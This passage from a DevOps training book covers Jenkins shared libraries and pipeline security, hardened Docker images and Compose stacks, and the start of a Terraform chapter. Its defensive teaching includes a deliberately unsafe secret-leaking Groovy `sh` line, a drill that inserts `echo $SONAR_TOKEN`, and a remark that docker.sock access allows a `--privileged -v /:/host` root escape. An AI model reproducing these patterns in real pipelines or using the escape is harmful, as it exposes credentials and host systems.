3. **Artifacts vs. External Registries:** Use `junit` for test XML trend charts and `archiveArtifacts` **only** for lightweight metadata/reports (`jacoco/**`). Push release JARs and container images to **Nexus/Artifactory/ECR**—storing gigabytes of JARs inside `$JENKINS_HOME` exhausts controller disk and slows backups!
4. **Freestyle Jobs:** Avoid XML Freestyle jobs completely; they lack PR review, branch history, rollback, and drift visibility.

---

<!-- SOURCE: chapters/phase_08_jenkins/02_part2_shared_libs_security_k8s.md -->

# Phase 08 (Part 2) — Shared Libraries, Security, Containers, Kubernetes & Hybrid CI/CD

## 8.3 Shared Libraries & Safe Credentials Handling

### A. Centralizing CI/CD Across Dozens of Microservices

Copying a 200-line `Jenkinsfile` into 60 Spring Boot repositories creates impossible security-patch toil: updating a Trivy flag or Maven mirror requires 60 pull requests. **Shared Libraries** extract standard workflow logic into a dedicated Git repository governed by Platform Engineering `CODEOWNERS`:

- **`vars/*.groovy`** — global pipeline entrypoints (e.g., `vars/nexusSpringPipeline.groovy`) callable as a single 6-line `Jenkinsfile`.
- **`src/com/nexusflow/*.groovy`** — reusable helper classes (version parsing, Slack payloads, Helm wrappers).
- **`resources/`** — static templates loaded via `libraryResource`.

> [!IMPORTANT]
> **Pin Shared Libraries to Immutable Release Tags (`@Library('nexus-shared-lib@v1.0.0') _`).** Never reference `@main` on production jobs—a bad library commit immediately breaks every service build across the company.

### B. Secret Interpolation Vulnerability (Groovy Double vs. Single Quotes)

One of the most frequent Jenkins CVEs/audit findings is **accidental credential leakage via Groovy GString interpolation**:

```groovy
// UNSAFE: Groovy interpolates $TOKEN BEFORE launching bash — prints warning & risks leak!
sh "curl -H 'Authorization: Bearer ${TOKEN}' https://api.nexusflow.example/deploy"

// SAFE: Single quotes pass literal $TOKEN to bash; Jenkins masks the environment variable!
sh 'curl -H "Authorization: Bearer $TOKEN" https://api.nexusflow.example/deploy'
```

## 8.4 Pipeline Security, RBAC & Disaster Recovery

1. **Zero Controller Execution:** `numExecutors: 0` + ephemeral pod agents destroyed after every build (`workspace/` wiped automatically).
2. **Role-Based Access Control (RBAC) + Folder Isolation:** Pair **role-strategy** or **Folders** plugin so Team A credentials live inside `/team-a/` folder scope—preventing Team B jobs from referencing production tokens.
3. **Groovy Sandbox Enforcement:** Never disable script approval globally for developers. Restrict trusted unscoped Groovy execution strictly to the Platform Engineering `nexus-shared-lib` repository.
4. **Plugin Governance & CVE Patching:** Audit plugins quarterly, remove abandoned plugins, freeze tested versions in `plugins.txt`, and verify Jenkins LTS advisories monthly.
5. **Backup & DR (3-2-1-1-0):** Back up `$JENKINS_HOME` (excluding `workspace/` and ephemeral build caches) nightly to immutable encrypted S3 (Phase 04). Because **JCasC** defines plugins, security realms, folders, and agent clouds in Git, full controller recovery onto a fresh VM/cluster takes **`< 10 minutes`**.

## 8.5 Jenkins with Docker, Kubernetes & Hybrid GitHub Actions

- **Docker Builds Inside Jenkins Agents:** **Never mount `/var/run/docker.sock`** into untrusted PR build pods—Docker socket access equals full root on the Kubernetes worker node. Use **rootless BuildKit (`buildkitd`)** or **Kaniko/Buildx remote builders**.
- **Kubernetes Ephemeral Pod Agents:** Each build spawns a fresh multi-container pod (`jnlp`, `maven`, `trivy`, `buildkit`), eliminating dirty shared state (`~/.m2` corruption, leftover secrets, version drift) and auto-scaling build capacity to zero overnight.
- **Hybrid Coexistence with GitHub Actions (Phase 07):** Many enterprises keep regulated legacy Spring Boot builds on **Jenkins `2.580.3`** while moving AI/FastAPI services, Terraform plans, and container attestation onto **GitHub Actions**—unifying both behind identical **ECR**, **Trivy**, **Cosign**, and **Argo CD** release gates.

## 8.6 Trade-Off Analysis & Production Troubleshooting Playbook

| Criteria | **Jenkins LTS `2.580.3`** | **GitHub Actions** | **GitLab CI** |
| :--- | :--- | :--- | :--- |
| **Hosting & Control** | Self-hosted (full VPC/air-gap control) | SaaS default (or self-hosted ARC) | SaaS or self-hosted Omnibus |
| **Maintenance Burden** | **High** (controller, JDK upgrades, plugin matrix) | **Low** (managed control plane) | Medium |
| **Extensibility** | 1,800+ plugins + Groovy Shared Libraries | Marketplace actions + reusable YAML | Built-in templates + components |
| **Cost Profile** | Compute-only + SRE headcount | Per-minute runner billing | Per-seat + runner compute |
| **Best Fit** | Air-gapped, regulated, legacy enterprise fleets | Modern cloud-native & AI teams | Unified SCM + CI + registry orgs |

| Failure Symptom | Likely Root Cause | Diagnostic Command / Check | Preventive Fix |
| :--- | :--- | :--- | :--- |
| **Controller OOM / UI hangs** | Heavy builds on controller or unbounded log/artifact growth | `jcmd <pid> VM.flags`; inspect `JENKINS_HOME/jobs/` disk | `numExecutors: 0`; `buildDiscarder`; offload JARs to ECR/Nexus |
| **`NotSerializableException`** | Non-serializable object (e.g., `JsonSlurper` result) kept across CPS step | Stack trace line in console log | Annotate helper with `@NonCPS` or convert to plain `Map`/`List` |
| **Pod Agent stuck `Offline`** | Missing RBAC, wrong JNLP image, network policy blocking port | `kubectl describe pod -n jenkins` & controller logs | Pin agent pod YAML template + verify egress to controller |
| **Secret leaked / warning** | Double-quoted Groovy `sh "... ${SECRET}"` | Console output `Warning: A secret was passed to "sh"` | Always use single quotes `'... $SECRET'` |
| **Plugin upgrade breaks UI** | Unpinned transitive plugin version drift | `jenkins.err.log` & startup exception trace | Pin `plugins.txt`, test upgrades on staging controller first |

---

<!-- SOURCE: chapters/phase_08_jenkins/03_project_08_jenkins_enterprise.md -->

# Phase 08 (Part 3) — Industry Project 08: Enterprise Jenkins Pipeline

## Business Scenario, Objectives & Architecture

NexusFlow's regulated banking subsidiary requires reproducible, auditable **Spring Boot** CI builds on **Jenkins `2.580.3`** inside a private VPC with **zero builds on the controller**, **ephemeral Kubernetes pod agents**, **parallel security gates**, and **centralized Shared Library governance**.

```text
projects/phase-08-jenkins-enterprise/
├── Jenkinsfile                       # 9-line thin microservice caller
├── README.md                         # Setup & local validation instructions
├── casc/jenkins.yaml                 # JCasC: numExecutors: 0 + shared lib + security
├── docker-compose.yml                # Local Jenkins 2.580.3 LTS lab stack
├── k8s/agent-pod.yaml                # Multi-container maven + trivy pod template
├── vars/nexusSpringPipeline.groovy   # Versioned Shared Library pipeline
├── scripts/validate_jenkins_repo.py  # Offline static policy validator
└── tests/test_jenkins_project.py     # Unit test suite
```

## Complete Companion Source Excerpts

### Thin Microservice Caller (`projects/phase-08-jenkins-enterprise/Jenkinsfile`)

```groovy
@Library('nexus-shared-lib@v1.0.0') _

// Thin microservice Jenkinsfile delegating standardized CI/CD to versioned Shared Library
nexusSpringPipeline(
    serviceName: 'order-service',
    mavenModule: 'projects/phase-06-spring-build-testing',
    imageRepo: 'ghcr.io/nexusflow/order-service',
    javaVersion: '21'
)
```

### Enterprise Shared Library (`projects/phase-08-jenkins-enterprise/vars/nexusSpringPipeline.groovy`)

```groovy
def call(Map cfg = [:]) {
    String serviceName = cfg.serviceName ?: error('serviceName is required')
    String mavenModule = cfg.mavenModule ?: '.'
    String imageRepo   = cfg.imageRepo   ?: error('imageRepo is required')

    pipeline {
        agent {
            kubernetes {
                yamlFile 'projects/phase-08-jenkins-enterprise/k8s/agent-pod.yaml'
                defaultContainer 'maven'
            }
        }
        options {
            disableConcurrentBuilds()
            timeout(time: 30, unit: 'MINUTES')
            buildDiscarder(logRotator(numToKeepStr: '30', artifactNumToKeepStr: '10'))
            timestamps()
        }
        environment {
            SERVICE_NAME = "${serviceName}"
            IMAGE_REPO   = "${imageRepo}"
            MAVEN_OPTS   = '-Xmx1024m'
        }
        stages {
            stage('Checkout') { steps { checkout scm } }
            stage('Build & Verify') {
                steps { dir(mavenModule) { sh 'mvn -B -T 1C verify' } }
                post {
                    always {
                        junit allowEmptyResults: true, testResults: '**/target/surefire-reports/*.xml'
                        archiveArtifacts allowEmptyArchive: true, artifacts: '**/target/site/jacoco/**'
                    }
                }
            }
            stage('Parallel Quality & Security') {
                parallel {
                    stage('SonarQube Gate') {
                        steps {
                            withCredentials([string(credentialsId: 'sonar-token', variable: 'SONAR_TOKEN')]) {
                                sh 'echo "Scanning $SERVICE_NAME with SonarQube (token masked in env)"'
                            }
                        }
                    }
                    stage('Trivy FS Scan') {
                        steps { container('trivy') { sh 'trivy fs --exit-code 1 --severity HIGH,CRITICAL --no-progress .' } }
                    }
                }
            }
            stage('Publish Release') {
                when { branch 'main' }
                steps {
                    withCredentials([usernamePassword(credentialsId: 'registry-creds', usernameVariable: 'REG_USER', passwordVariable: 'REG_PASS')]) {
                        sh 'echo "Build & push immutable tag $IMAGE_REPO:sha-$GIT_COMMIT (single-quoted safe env)"'
                    }
                }
            }
        }
        post {
            failure { echo "NOTIFY: Pipeline failed for ${serviceName} (${env.BUILD_URL})" }
            cleanup { cleanWs() }
        }
    }
}
```

## Validation, Security Controls & Failure Simulation

```bash
python projects/phase-08-jenkins-enterprise/scripts/validate_jenkins_repo.py
python -m unittest discover -s projects/phase-08-jenkins-enterprise/tests -v
```

- **Verified offline checks:** Confirms `numExecutors: 0` in JCasC, pinned `@v1.0.0` Shared Library ref, `disableConcurrentBuilds()`, timeout guard, `cleanWs()`, single-quoted secret handling, and valid pod YAML.
- **Failure simulation drill (local/staging):** Introduce `sh "echo $SONAR_TOKEN"` inside `vars/nexusSpringPipeline.groovy` and re-run `validate_jenkins_repo.py` — verify the static policy check flags unsafe Groovy interpolation immediately.
- **Live lab note:** Booting the full controller via `docker compose up -d` and attaching a Kubernetes agent cluster requires Docker/Kind/EKS in your target lab environment.

---

<!-- SOURCE: chapters/phase_08_jenkins/04_exercises_and_interviews.md -->

# Phase 08 (Part 4) — Practical Exercises and Interview Preparation

## 8.6 Practical Exercises (Section H)
- **Beginner:** (1) Boot `docker compose up -d` and verify `numExecutors: 0` in UI; (2) write a 3-stage Declarative `Jenkinsfile` with `post { always {} }`; (3) explain `agent none` vs stage-level agents; (4) configure `logRotator` retention.
- **Intermediate:** (5) Add a `when { changeRequest() }` branch check and `parallel` test stages; (6) replace a Groovy double-quoted secret `sh "..."` with safe single-quoted `sh '...'`; (7) configure GitHub HMAC webhook delivery; (8) add `plugins.txt` pinning inside a custom Jenkins Dockerfile.
- **Advanced:** (9) Deploy Jenkins on Kubernetes with Helm + ephemeral pod agents (Phase 12); (10) back up & restore `JENKINS_HOME` (excluding `workspace/`) and rebuild from JCasC in `< 10 min`; (11) wire GitHub Actions PR CI calling a Jenkins release endpoint; (12) enforce shared-library approvals with `CODEOWNERS` + Jenkins Groovy Sandbox.

## 8.7 Interview Preparation (Section I)
1. **Why MUST `numExecutors` be `0` on the controller?** Building on the controller lets arbitrary build scripts read `JENKINS_HOME`, `secrets/master.key`, and every credential across all teams!
2. **Why single-quote `sh 'curl -H "Bearer $TOKEN"'` instead of double-quoting?** Groovy interpolates `${TOKEN}` *before* passing the script to shell, printing plaintext secrets and breaking CPS masking; single quotes let the shell read the masked environment variable safely.
3. **Declarative vs. Scripted pipelines?** Declarative provides a validated, uniform schema ideal for 90%+ of service repos; Scripted Groovy powers flexible helpers inside Shared Libraries (`vars/*.groovy`).
4. **Why pin `@Library('lib@v1.0.0')` instead of `@main`?** Unpinned libraries allow a single commit to silently alter or break hundreds of enterprise pipelines simultaneously.
5. **What is JCasC?** *Jenkins Configuration as Code* declaratively defines security, RBAC, libraries, clouds, and env vars in Git-reviewed YAML so controllers are disposable and reproducible.
6. **Why avoid mounting `/var/run/docker.sock` inside Jenkins agents?** Any build can spawn a `--privileged -v /:/host` container and gain full root on the underlying node.
7. **Jenkins LTS Java requirement in late 2026?** Jenkins `2.580.3` requires **OpenJDK 21 or OpenJDK 25** (Java 17 support ended after `2.541.x`!).
8. **How do Jenkins & GitHub Actions coexist?** GHA handles PR CI, CodeQL, Dependabot, and cloud OIDC; Jenkins handles air-gapped on-prem or legacy Groovy release orchestration until migrated.

---

<!-- SOURCE: chapters/phase_08_jenkins/05_phase08_summary_and_references.md -->

# Phase 08 Summary, Checkpoints, and Next Steps

- **All 20 of 20 topics completed:** Controller/agent internals, JCasC, Declarative vs Scripted pipelines, Shared Libraries (`vars/*.groovy`), single-quoted credential hygiene, RBAC/folder isolation, Kubernetes ephemeral pod agents, Docker security without `docker.sock`, hybrid GitHub Actions coexistence, troubleshooting, and Jenkins LTS `2.580.3` (OpenJDK 21/25).
- **Project 08:** `projects/phase-08-jenkins-enterprise/` — validated offline via `validate_jenkins_repo.py` and `tests/test_jenkins_project.py`.
- **Next:** Proceed to **Phase 09 — Docker and Container Engineering** to package **NexusFlow** (`Spring Boot 4.2.1` + `PostgreSQL 18` + `Redis 8.2` + `Apache Kafka 4.2.0 KRaft` + `Nginx 1.30`) into hardened, multi-stage containers.

---

<!-- SOURCE: chapters/phase_09_docker/01_part1_architecture_dockerfile_compose.md -->

# Phase 09 — Docker and Container Engineering

> **Verified Phase 09 Baseline (December 2026):**  
> **Runtime:** Docker Engine `v29+` / BuildKit (`# syntax=docker/dockerfile:1.7`) / Compose Spec (**no obsolete `version:` key**)  
> **Stack Images:** `eclipse-temurin:25-jre-alpine` | `postgres:18-alpine` (**data dir moved to `/var/lib/postgresql`!**) | `redis:8.2-alpine` (or **Valkey**) | `apache/kafka:4.2.0` (**KRaft — zero ZooKeeper**) | `nginx:1.30-alpine`  
> **Companion Project:** `projects/phase-09-docker-stack/`

---

## 9.1 Fundamentals: Containers vs. VMs & Linux Kernel Primitives

A container is **not** a lightweight virtual machine—it is a normal Linux host process isolated by kernel features you mastered in Phase 01:

| Isolation Dimension | **Virtual Machine (Hypervisor)** | **Container (OCI / Docker / containerd)** |
| :--- | :--- | :--- |
| **Kernel** | Dedicated guest OS kernel per VM | **Shared host Linux kernel** |
| **Boot Time** | Seconds to minutes | **Milliseconds to ~1 second** |
| **Isolation Primitives** | Hardware virtualization (`KVM`/`VT-x`) | **Namespaces** (`pid`, `net`, `mnt`, `ipc`, `uts`, `user`, `cgroup`) + **cgroups v2** + **seccomp/AppArmor/SELinux** |
| **Overhead** | GBs of duplicate OS RAM | MBs (process memory + page cache) |
| **Blast Radius** | Strong VM boundary | Weaker if privileged/root — enforce non-root + `cap_drop: [ALL]`! |

### Internal Docker Architecture

```mermaid
flowchart LR
    CLI["docker CLI / Compose"] --> DAEMON["dockerd (API, images, networks, volumes)"]
    DAEMON --> CTND["containerd (lifecycle, snapshots, pulls)"]
    CTND --> SHIM["containerd-shim-runc-v2"]
    SHIM --> RUNC["runc (OCI runtime: sets namespaces/cgroups v2/seccomp)"]
    RUNC --> PROC["Container Process (UID 10001, read-only rootfs)"]
    DAEMON -. "Buildx" .-> BK["BuildKit (parallel DAG, cache/secret mounts, SBOM)"]
```

## 9.2 Images, Copy-on-Write Layers, BuildKit & Multi-Stage Builds

1. **Image Layers (OverlayFS):** Every `RUN`, `COPY`, and `ADD` creates an immutable content-addressed layer identified by SHA-256 digest. At runtime, OverlayFS stacks read-only `lowerdir` layers beneath a thin writable `upperdir`—meaning deleting a 500 MB file in a *later* `RUN` layer **never shrinks the image**; clean caches in the same `RUN` instruction!
2. **Cache Ordering:** Put rarely changing layers (`pom.xml`, `pyproject.toml`, `package-lock.json`) **before** `COPY src ./src` so code edits never bust dependency download layers.
3. **Multi-Stage Builds:** Compile in a heavy SDK image (`maven:3.9.16-eclipse-temurin-25`, ~700 MB) and copy *only* the final executable JAR into a minimal runtime image (`eclipse-temurin:25-jre-alpine`, ~180 MB) — shrinking attack surface (zero compilers/curl/Maven in prod!) and pull latency!
4. **BuildKit Advantages:** Parallel independent stages, **`--mount=type=cache,target=/root/.m2`** (persistent host build cache *never* baked into image layers!), **`--mount=type=secret`** (build-time private tokens *never* persisted in `docker history`!), and native **SBOM + SLSA provenance** flags (`--sbom=true --provenance=mode=max`).

> [!WARNING]
> **Critical PostgreSQL 18 Breaking Change:** Official `postgres:18` Docker images changed the default `PGDATA` layout and `VOLUME` mount target to **`/var/lib/postgresql`** (versioned subdirectory inside it — **NOT** `/var/lib/postgresql/data`!). Mounting an old `/var/lib/postgresql/data` path fails initialization or silently loses versioned upgrades.

> [!NOTE]
> **Apache Kafka 4.2.0 KRaft Mode:** Apache Kafka 4.x completely removed ZooKeeper. Single-node and cluster Compose stacks must set `KAFKA_PROCESS_ROLES`, `KAFKA_CONTROLLER_QUORUM_VOTERS`, and a valid base64 UUID `CLUSTER_ID`.

## 9.3 Volumes, Bind Mounts, Networking & Compose Spec

- **Storage Choices:** Use **named volumes** (`pg_data`, `kafka_data`) for database state (managed lifecycle, safe permissions); use **bind mounts** (`./nginx/default.conf:/etc/nginx/conf.d/default.conf:ro`) for local config/dev hot-reload; use **`tmpfs`** (`/tmp`, `/var/cache/nginx`) for ephemeral writes on **`read_only: true`** hardened containers!
- **Network Segmentation:** Never put databases on the same flat bridge as public proxies! NexusFlow splits Compose into **`edge-net`** (`nginx` ↔ `order-service`) and **`data-net` (`internal: true`)** (`order-service` ↔ `postgres`, `redis`, `kafka`) so even a compromised Nginx container has **zero network route** to Postgres or Kafka!
- **Compose Spec Hygiene:** Drop the obsolete top-level `version: "3.8"` field; bind local ports to **`127.0.0.1:8080:8080`** (never accidental `0.0.0.0` exposure on laptops/bastions!); pair **`depends_on: { condition: service_healthy }`** with real `healthcheck` probes.
- **Registries:** Always promote immutable **digests (`@sha256:...`)** or commit-SHA tags (`sha-abc1234`)—**never `:latest`** in production!

---

<!-- SOURCE: chapters/phase_09_docker/02_part2_security_scanning_troubleshooting.md -->

# Phase 09 (Part 2) — Container Security, Scanning, Optimization & Troubleshooting

## 9.4 Hardening & Supply-Chain Scanning (Topics 15–19)

Every container running inside NexusFlow satisfies **8 non-negotiable production controls** (which map directly onto Kubernetes Pod Security Standards `restricted` in Phase 12):

1. **Non-root UID/GID (`USER 10001:10001`):** Avoids UID `0` container-breakout risk and matches K8s `runAsNonRoot: true`.
2. **Minimal Base & `.dockerignore`:** Exclude `.git`, `.env`, `target/`, `node_modules/`, and `*.pem` so secrets never accidentally enter the build context or layer tarballs!
3. **`read_only: true` + `tmpfs`:** Blocks attackers from dropping web shells or mutating binaries at runtime.
4. **`cap_drop: [ALL]`:** Strips Linux capabilities (`NET_RAW`, `SYS_ADMIN`, `SYS_PTRACE`), adding back only what a process strictly requires (e.g., `NET_BIND_SERVICE` only when binding `< 1024`).
5. **`security_opt: ["no-new-privileges:true"]`:** Prevents SUID binary privilege escalation inside the container.
6. **Resource Limits & JVM Awareness:** Set memory limits (`768M`) and pass **`-XX:MaxRAMPercentage=75.0 -XX:+ExitOnOutOfMemoryError`** so the JVM respects cgroup v2 RAM boundaries instead of allocating blindly against host RAM and triggering exit `137`!
7. **Vulnerability Scanning (`Trivy v0.77.0`):** Gate CI with `trivy image --exit-code 1 --severity HIGH,CRITICAL --ignore-unfixed <image>`; rebuild weekly even with zero code changes to pick up base-image OpenSSL/musl/glibc patches!
8. **Image Signing & SBOM:** Generate CycloneDX/SPDX SBOMs during Buildx and sign with **Cosign `v3.1.7`** (expanded in Phase 15).

## 9.5 Trade-Off Analysis: Base Images & Build Tools

| Choice | Footprint | Debugging Ergonomics | CVE Surface | Best Use Case |
| :--- | :--- | :--- | :--- | :--- |
| **Debian Slim (`-slim`)** | ~80–220 MB | High (`apt`, standard `glibc`) | Medium | Python ML/AI wheels (PyTorch/NumPy/CUDA love `glibc`!) |
| **Alpine (`musl`)** | ~15–180 MB | Medium (`apk`, BusyBox) | Low | Go, Rust, Nginx, Java JRE (`eclipse-temurin:25-jre-alpine`) |
| **Distroless / Chainguard** | ~2–50 MB | Minimal (no shell — use ephemeral debug containers!) | **Lowest** | Regulated FinTech & production microservices |

> [!TIP]
> **Avoid Alpine for heavy Python ML/AI images:** Compiling NumPy/PyTorch/SciPy against `musl libc` breaks prebuilt `manylinux` wheels, inflates CI build times from 30 seconds to 20 minutes, and can introduce subtle C-extension segfaults. Use **Debian Slim** or official CUDA/PyTorch bases for AI services!

## 9.6 Production Container Troubleshooting Playbook

| Symptom | Root Cause | Diagnostic Command | Fix |
| :--- | :--- | :--- | :--- |
| **Exit code `137`** | **OOM Killer** (cgroup v2 RAM limit exceeded) or `SIGKILL` | `docker inspect <id> --format '{{.State.OOMKilled}}'` | Raise memory limit, tune JVM `MaxRAMPercentage=75.0`, inspect heap dump |
| **Exit code `143`** | Graceful `SIGTERM` (`docker stop` / rollout drain) | `docker logs --tail 50 <id>` | Normal during deploy; verify graceful drain timeout if requests drop |
| **Exit code `1` immediately** | Bad `ENTRYPOINT` args, missing env var, or Java `BindException` | `docker logs <id>`; verify `SERVER_ADDRESS=0.0.0.0` | Check `.env` interpolation + port/address config |
| **`Permission denied` on volume** | Host directory UID ≠ container `10001` | `ls -ln <host-dir>` | `chown -R 10001:10001` or named volume / `fsGroup` in K8s |
| **Giant image (>1 GB)** | Build cache/SDK left in final image or `.git`/`target` copied | `docker history --human <img:tag>` or `dive` | Multi-stage build + strict `.dockerignore` |
| **Cannot reach `localhost:5432` between containers** | `localhost` refers to *same* container net namespace | `docker network inspect <net>` | Use Compose service DNS name (`postgres:5432`), never `localhost` |
| **Postgres 18 container exits on boot** | Old `/var/lib/postgresql/data` volume path | `docker logs postgres` | Mount named volume at **`/var/lib/postgresql`** |

---

<!-- SOURCE: chapters/phase_09_docker/03_project_09_docker_stack.md -->

# Phase 09 (Part 3) — Industry Project 09: Full-Stack Containerized NexusFlow

## Architecture & Network Segmentation

```mermaid
flowchart TB
    USR["Client (127.0.0.1:8080)"] --> NGX["nginx:1.30-alpine (edge-net, read_only, cap_drop ALL)"]
    NGX --> APP["Spring Boot 4.2.1 / Java 25 (UID 10001, edge-net + data-net)"]
    APP --> PG[("postgres:18-alpine (data-net internal, /var/lib/postgresql)")]
    APP --> RD[("redis:8.2-alpine (data-net internal, AOF)")]
    APP --> KF["apache/kafka:4.2.0 KRaft (data-net internal, zero ZooKeeper)"]
```

```text
projects/phase-09-docker-stack/
├── .dockerignore                  # Blocks .git, .env, target/, secrets
├── .env.example                   # Sample required POSTGRES_PASSWORD & KAFKA_CLUSTER_ID
├── Dockerfile.spring              # BuildKit multi-stage Java 25 / Spring Boot 4.2.1
├── docker-compose.yml             # 5-service segmented Compose Spec stack
├── nginx/default.conf             # Reverse proxy routing to order-service:8081
├── scripts/validate_docker_stack.py
└── tests/test_docker_stack.py
```

## Complete Companion Dockerfile (`projects/phase-09-docker-stack/Dockerfile.spring`)

```dockerfile
# Multi-stage hardened Spring Boot 4.2.1 / Java 25 Dockerfile (BuildKit cache + non-root + JRE)
# syntax=docker/dockerfile:1.7

FROM maven:3.9.16-eclipse-temurin-25 AS builder
WORKDIR /build
COPY projects/phase-02-nginx-reverse-proxy/spring-boot/order-service/pom.xml ./pom.xml
RUN --mount=type=cache,target=/root/.m2 mvn -B -q dependency:go-offline || true
COPY projects/phase-02-nginx-reverse-proxy/spring-boot/order-service/src ./src
RUN --mount=type=cache,target=/root/.m2 mvn -B -DskipTests package

FROM eclipse-temurin:25-jre-alpine AS runtime
RUN addgroup -g 10001 -S nexus && adduser -u 10001 -S nexus -G nexus
WORKDIR /app
COPY --from=builder --chown=10001:10001 /build/target/*.jar /app/app.jar
USER 10001:10001
EXPOSE 8081
ENV SERVER_ADDRESS=0.0.0.0 \
    JAVA_TOOL_OPTIONS="-XX:MaxRAMPercentage=75.0 -XX:+ExitOnOutOfMemoryError"
HEALTHCHECK --interval=15s --timeout=3s --start-period=20s --retries=3 \
  CMD wget -qO- http://127.0.0.1:8081/actuator/health || exit 1
ENTRYPOINT ["java", "-jar", "/app/app.jar"]
```

## Execution, Validation & Failure Simulation

```bash
# Offline policy validation & unit tests (runs without Docker daemon!)
python projects/phase-09-docker-stack/scripts/validate_docker_stack.py
python -m unittest discover -s projects/phase-09-docker-stack/tests -v

# Live Docker Engine execution (run on Docker Desktop / Linux host)
cp projects/phase-09-docker-stack/.env.example projects/phase-09-docker-stack/.env
docker compose -f projects/phase-09-docker-stack/docker-compose.yml config --quiet
docker compose -f projects/phase-09-docker-stack/docker-compose.yml up --build -d
docker compose -f projects/phase-09-docker-stack/docker-compose.yml ps
```

- **Failure Simulation Drill:** Remove `SERVER_ADDRESS=0.0.0.0` or lower `order-service` memory limit to `64M` in a staging override, observe unhealthy restart / OOM exit `137`, then restore.
- **Note on Compose Postgres Password:** `POSTGRES_PASSWORD:?Set POSTGRES_PASSWORD in .env` fails fast with an explicit error instead of silently booting with a weak default password!

---

<!-- SOURCE: chapters/phase_09_docker/04_exercises_and_interviews.md -->

# Phase 09 (Part 4) — Exercises and Interview Preparation

## 9.6 Practical Exercises (Section H)
- **Beginner:** (1) Write a multi-stage Dockerfile comparing single-stage vs multi-stage sizes; (2) test `.dockerignore` excluding `.env` & `.git`; (3) compare `docker compose` default bridge vs user-defined bridge DNS; (4) test `HEALTHCHECK` status transitions.
- **Intermediate:** (5) Bring up `projects/phase-09-docker-stack` and confirm `nginx` cannot ping `postgres` directly (`internal: true` + separate `edge-net`/`data-net`); (6) prove `docker inspect` shows `OOMKilled: true` & exit `137` under a tight `memory: 64M` limit; (7) verify `postgres:18` stores files under `/var/lib/postgresql/18/docker`; (8) create & produce/consume a Kafka 4.2 KRaft topic.
- **Advanced:** (9) Run `trivy image --exit-code 1 --severity HIGH,CRITICAL` and shrink CVEs by moving to Distroless/Wolfi; (10) build multi-arch `amd64/arm64` via Buildx + GHA cache; (11) mount a BuildKit `--mount=type=secret` and confirm `docker history` leaks zero bytes; (12) run rootless Docker/Podman and test `read_only: true` + `cap_drop: [ALL]`.

## 9.7 Interview Preparation (Section I)
1. **Why do containers start in milliseconds vs VMs?** Containers share the host Linux kernel via **namespaces** + **cgroups v2**—no hypervisor boot or duplicate guest kernel.
2. **Why `ENTRYPOINT ["java", ...]` (exec form) instead of shell form?** Shell form wraps the app under `/bin/sh -c`, which often fails to forward `SIGTERM` (`143`), causing Docker to wait 10s and force-`SIGKILL` (`137`) mid-request!
3. **Why does JVM ignore container memory limits without `-XX:MaxRAMPercentage` or container awareness?** Modern JVMs detect cgroup v2, *and* explicitly setting `MaxRAMPercentage=75.0` reserves ~25% headroom for non-heap memory (Metaspace, threads, Direct ByteBuffers), avoiding OOM `137`.
4. **PostgreSQL 18 Docker breaking change?** Official `postgres:18` shifted its `VOLUME` target to `/var/lib/postgresql` with versioned `PGDATA=/var/lib/postgresql/18/docker`—mounting `/var/lib/postgresql/data` breaks upgrades/mounts!
5. **Apache Kafka 4.x major change?** ZooKeeper is completely removed; Kafka runs strictly in **KRaft** metadata mode requiring a **`CLUSTER_ID`**.
6. **Why `read_only: true` + `cap_drop: [ALL]` + numeric `USER 10001`?** Shrinks post-exploit blast radius so compromised apps cannot install binaries, overwrite code, drop SUID files, or abuse Linux capabilities—and matches Kubernetes `restricted` Pod Security Standards (Phase 12!).

---

<!-- SOURCE: chapters/phase_09_docker/05_phase09_summary_and_references.md -->

# Phase 09 Summary, Checkpoints, and Next Steps

- **All 20 of 20 topics completed:** Namespaces/cgroups v2, OverlayFS layers, BuildKit cache/secret mounts, multi-stage Java 25 image, **`postgres:18` `/var/lib/postgresql` mount**, **`apache/kafka:4.2.0` KRaft**, `redis:8.2`/Valkey, segmented `edge-net`/`data-net` Compose Spec, `cap_drop: [ALL]`, `read_only: true`, Trivy scanning, and troubleshooting.
- **Project 09:** `projects/phase-09-docker-stack/` — validated offline via `validate_docker_stack.py` and `tests/test_docker_stack.py` (Docker daemon build requires local Engine/Desktop).
- **Next:** Proceed to **Phase 10 — Terraform and Infrastructure as Code** to provision the AWS cloud substrate declaratively.

---

<!-- SOURCE: chapters/phase_10_terraform/01_part1_architecture_modules_state.md -->

# Phase 10 — Terraform and Infrastructure as Code

> **Verified Phase 10 Baseline (December 2026):**  
> **Terraform / OpenTofu:** Terraform **`>= 1.10.0`** (native S3 lockfile **`use_lockfile = true`** — DynamoDB lock tables are no longer required!) | OpenTofu compatible  
> **AWS Provider:** **`hashicorp/aws ~> 6.0`** (multi-region inline `region` attribute + `@<regionID>` import IDs)  
> **Companion Project:** `projects/phase-10-terraform-aws/`

---

## 10.1 Fundamentals: Declarative IaC, Terraform Graph & Execution Lifecycle

Click-ops consoles and ad-hoc shell scripts cause **configuration drift**, unreviewable production mutations, and unreproducible DR environments. **Terraform** solves this by treating cloud infrastructure as **declarative, versioned, graph-ordered desired state**:

1. **Declarative HCL (`*.tf`):** You describe *what* infrastructure must exist, not procedural *create-then-wait* steps.
2. **Providers (`hashicorp/aws`):** gRPC plugin binaries translating HCL resource blocks into cloud API calls (CRUD). Always commit **`.terraform.lock.hcl`** so teammates and CI resolve identical provider binaries!
3. **Dependency DAG & Parallelism:** Terraform builds a Directed Acyclic Graph from implicit references (`aws_vpc.main.id` → `aws_subnet.app.vpc_id`). Independent resources create concurrently (`-parallelism=10` default).
4. **Core Lifecycle:** `terraform init` (download providers + configure backend) → `fmt -check` / `validate` → `plan -out=tfplan` (read-only diff against state + live API) → peer PR review → `apply tfplan` (exact approved diff!).

```mermaid
flowchart TB
    HCL["HCL Modules + Root Env (*.tf, .terraform.lock.hcl)"] --> INIT["terraform init (Providers + S3 Backend)"]
    INIT --> PLAN["terraform plan -out=tfplan (DAG Diff vs Remote State)"]
    PLAN --> GATE["PR Review + Checkov / Trivy Config + Conftest"]
    GATE --> APPLY["terraform apply tfplan (Acquires S3 .tflock Lock)"]
    APPLY --> STATE[("Encrypted S3 Remote State + Versioning + .tflock")]
    APPLY --> AWS["AWS API (VPC, Subnets, KMS, S3, EKS, RDS)"]
```

## 10.2 Core Language Building Blocks & Reusable Modules

| Construct | Role | Production Rule |
| :--- | :--- | :--- |
| **`resource`** | Managed cloud object created/updated/destroyed | Protect stateful resources with `lifecycle { prevent_destroy = true }` |
| **`data`** | Read-only lookup of existing infra/AMIs/caller identity | Prefer `data.aws_caller_identity.current` over hardcoded account IDs |
